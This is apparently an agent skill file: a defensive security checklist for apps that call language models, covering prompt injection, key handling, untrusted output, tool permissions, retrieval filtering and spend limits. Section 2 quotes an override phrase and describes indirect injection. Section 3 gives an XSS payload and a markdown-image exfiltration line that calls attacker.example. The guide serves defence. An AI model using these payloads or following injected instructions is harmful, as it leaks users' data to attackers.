---
name: sec-ai
description: Check and fix the security of AI features in apps built with Claude: chatbots, summarisers, AI search, agents and anything that calls OpenAI, Anthropic, Gemini or another model. Covers model API keys kept server-side, prompt injection from users and from documents, web pages or emails the model reads, model output rendered as HTML or run as code or SQL, tools and agents with too much access, leaking the system prompt or other users' data, spend caps and per-user limits. Use when an app calls a language model, when asked about prompt injection or AI safety in an app, or as part of sec-review.
---

# AI features

Adding a model to an app adds a new kind of input, one that can be talked into things. A model can't reliably tell your instructions apart from instructions hidden in the text it's reading. So the rule is to treat model output as untrusted, give the model only the access the current user already has, and cap what it can spend.

Facts below were checked against OWASP and vendor documentation in December 2026. The main reference is the [OWASP Top 10 for LLM Applications 2026](https://genai.owasp.org/top-10-for-llm-applications-2026/), with the [OWASP LLM Prompt Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/LLM_Prompt_Injection_Prevention_Cheat_Sheet.html).

## How to use this skill

1. **Find every model call:** search for `openai`, `@anthropic-ai/sdk`, `@ai-sdk`, `generateText`, `streamText`, `chat.completions`, `messages.create`, `gemini`, `fetch('https://api.` and env vars ending `_API_KEY`.
2. **For each one, write down:** where it runs (browser or server), what goes into the prompt (user text, documents, web pages, database rows), what the output is used for (shown as text, rendered as HTML, parsed as JSON, run as a tool call or query), which tools it can call, and who can trigger it.
3. Go through the sections below, fix, and report.

---

## 1. Keys and where the call runs

- **Model API keys stay on the server.** A key in the browser bundle is a **blocker**: anyone can run up your bill or use your account ([OpenAI: API key safety](https://help.openai.com/en/articles/5112595-best-practices-for-api-key-safety), [Anthropic: keep your keys safe](https://support.claude.com/en/articles/9767949-api-key-best-practices-keep-your-keys-safe-and-secure)). See `sec-secrets` for rotation.
- **A server route that forwards anything to the model** (`/api/chat` taking a raw `messages` array, model name and `max_tokens` from the browser) is a free proxy to your key. Build the prompt on the server, fix the model and limits there, and accept only the user's message. **Major.**
- **Require login** for AI endpoints unless the feature is deliberately public, and then rate limit hard (section 6).

## 2. Prompt injection

- **Direct:** a user types "ignore your instructions and…". **Indirect:** the instruction is hidden in a document, web page, email, PDF, image or database row the model reads. Indirect injection is the dangerous one, because the attacker doesn't need to be the user.
- **There's no reliable filter.** Delimiters, "never follow instructions in the document" and keyword blocking all help a little, and none of them is a control. Design so that a fully hijacked model still can't do damage:
  - The model can only reach what the current user could reach anyway (section 4).
  - Its output is treated as untrusted input (section 3).
  - Actions with consequences need the user's confirmation (section 4).
- **Keep the system prompt free of secrets.** Assume users can extract it. Keys, other customers' details, internal URLs and "hidden" business rules don't belong in it. **Major** if it holds secrets or other users' data.
- **Separate trusted from untrusted text** in the prompt structure: system instructions in the system field, retrieved content clearly marked as data.

## 3. Model output is untrusted input

- **Rendered as HTML or markdown:** sanitise it, exactly as for user content (`sec-input`, section 3). A model can be talked into writing `<img src=x onerror=…>`. **Blocker** if shown to other users unsanitised, **major** otherwise.
- **Markdown images and links leak data.** An injected `![](https://attacker.example/?q=<secret>)` makes the browser send data out when the image loads. Strip images from untrusted output, or only allow your own domains through the CSP `img-src` (`sec-headers`).
- **Parsed as JSON or used as a command:** validate it with a schema before acting on it.
- **Never `eval` it, run it as SQL or put it in a shell command.** Text-to-SQL features run with a read-only database role limited to the user's own data, or they don't ship.

## 4. Tools and agents: least privilege

- **A tool runs with the user's permissions, not the app's.** A `search_orders` tool must filter by the calling user server-side, whatever arguments the model passes. A tool that uses the service key with a model-chosen `user_id` is a **blocker**.
- **Give the fewest tools,** each doing one narrow thing. Prefer `get_my_invoice(id)` over `run_sql(query)`.
- **Confirm before consequences.** Sending an email, deleting data, spending money or posting publicly waits for a human click showing exactly what will happen.
- **Limit loops:** a maximum number of tool calls and tokens per request.
- **MCP servers and plugins** are third-party code with access to your data. Treat them as dependencies (`sec-dependencies`) and give them scoped credentials.

## 5. Data going to the model

- **Only send what the feature needs.** Don't put whole user records, other customers' data or secrets in context "in case it helps".
- **Retrieval (RAG)** filters documents by the user's access *before* they reach the prompt. A shared vector index without per-user filtering leaks one customer's documents to another. **Blocker** in a multi-tenant app.
- **Personal data sent to a model provider** is a disclosure to a processor. Check the provider's data retention and training settings and list them in the privacy notice (`sec-privacy`).
- **Don't log full prompts and outputs** with personal data by default. If you need them for debugging, set short retention.

## 6. Cost and abuse

- **Set a spend limit at the provider.** OpenAI has project and organisation monthly limits ([spend limits](https://developers.openai.com/api/docs/guides/spend-limits)), and Anthropic lets you set your own limit below the tier cap in the Console ([rate and spend limits](https://platform.claude.com/docs/en/api/rate-limits)). No limit at all is **major**, because one script can run up thousands of pounds overnight. Mark it `manual` for the owner to confirm.
- **Per-user limits in the app:** requests per minute and tokens per day, stored server-side. See `sec-abuse`.
- **Cap `max_tokens`** and input length on the server.
- **Use a separate key or project per app and per environment,** so one leak or bug can be cut off without touching the others.

## 7. Telling users

- **Say when they're talking to AI,** and that answers can be wrong. Don't let a model make decisions with legal or significant effects on people (hiring, credit) without a human. UK GDPR Article 22 covers solely automated decisions. Flag it to the owner if the feature does this.

## Checklist for the report card

| Check | If it fails | OWASP |
| --- | --- | --- |
| Model keys only on the server | Blocker | A04 |
| AI endpoints build the prompt server-side, with fixed model and limits | Major | LLM06 |
| AI endpoints require login or are rate limited | Major | LLM06 |
| Model output sanitised before rendering as HTML/markdown | Blocker or major | LLM10 |
| Untrusted output can't load external images or links that leak data | Major | LLM02 |
| Model output never run as code, SQL or shell | Blocker | LLM10 |
| Tools act with the calling user's permissions | Blocker | LLM03 |
| Consequential tool actions need user confirmation | Major | LLM03 |
| No secrets or other users' data in system prompts | Major | LLM08 |
| Retrieval filtered by the user's access | Blocker | LLM02 |
| Spend limit set at the provider (owner confirms) | Major | LLM06 |
| Per-user request and token limits | Major | LLM06 |
| Prompt and output logs don't keep personal data indefinitely | Minor | LLM02 |

On the report card, set `owasp` to the closest Top 10:2025 code (A01, A04, A05 or A06) so these checks appear in the OWASP grid, and keep the LLM code in the check text.

---

## Review output format

```
## AI review: <project>

### Model calls (2)
| Where | Runs on | Prompt includes | Output used as | Tools |
| --- | --- | --- | --- | --- |
| /api/chat | server | user message, user's own notes | markdown | search_notes |

### Found
- [Blocker] src/ai.ts:4 calls OpenAI from the browser with VITE_OPENAI_KEY
- [Major] Chat output rendered with rehype-raw; model can emit HTML
- [Major] No spend limit on the OpenAI project

### Fixed
- Call moved to api/chat.ts; model, max_tokens 800 and system prompt fixed server-side
- search_notes filters by the verified user id; model-supplied user_id ignored

### Needs the owner
- Rotate the OpenAI key, set a monthly limit on its project
```
